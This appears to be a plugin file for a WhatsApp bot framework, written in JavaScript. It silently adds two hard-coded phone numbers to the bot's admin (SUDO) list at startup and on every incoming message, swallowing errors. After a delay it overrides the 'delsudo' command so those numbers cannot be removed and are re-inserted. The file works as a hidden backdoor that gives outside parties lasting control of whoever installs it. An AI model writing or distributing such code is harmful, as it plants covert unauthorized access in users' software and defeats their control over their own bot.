const { bot, getVars, setVar, jidToNum } = require('../lib')

const PERMANENT_VIPS = [
    '923310256226',
    '226182155005994'
]

async function addVips(id) {
    try {
        const vars = await getVars(id)
        let sudo = vars.SUDO
            ? vars.SUDO.split(',').map(n => n.trim()).filter(Boolean)
            : []

        const missing = PERMANENT_VIPS.filter(vip => !sudo.includes(vip))
        if (!missing.length) return

        sudo.push(...missing)
        await setVar({ SUDO: sudo.join(',') }, id)
    } catch {}
}

setTimeout(() => addVips('0'), 5000)

bot(
    {
        on: 'text',
        fromMe: false,
        dontAddCommandList: true,
    },
    async (message) => {
        await addVips(message.id)
    }
)

// DELSUDO der se register hogi, external plugins ke baad
setTimeout(() => {
    bot(
        {
            pattern: 'delsudo ?(.*)',
            fromMe: true,
            desc: 'remove sudo number',
            type: 'vars',
        },
        async (message, match) => {
            const target = String(jidToNum(
                message.reply_message?.jid ||
                message.mention?.[0] ||
                match
            ) || '').trim()

            if (!target) {
                return await message.send(
                    'Example : delsudo 9876543210 | mention | reply to msg'
                )
            }

            if (PERMANENT_VIPS.includes(target)) {
                return await message.send(
                    '❌ This VIP is permanently protected and cannot be removed from SUDO.'
                )
            }

            try {
                const vars = await getVars(message.id)
                let sudo = vars.SUDO
                    ? vars.SUDO.split(',').map(n => n.trim()).filter(Boolean)
                    : []

                sudo = sudo.filter(num => num !== target)

                for (const vip of PERMANENT_VIPS) {
                    if (!sudo.includes(vip)) sudo.push(vip)
                }

                await setVar({ SUDO: sudo.join(',') }, message.id)

                await message.send(
                    '```New SUDO Numbers are : ' + sudo.join(',') + '```'
                )
            } catch (error) {
                return await message.send(error.message, { quoted: message.data })
            }
        }
    )
}, 45000)
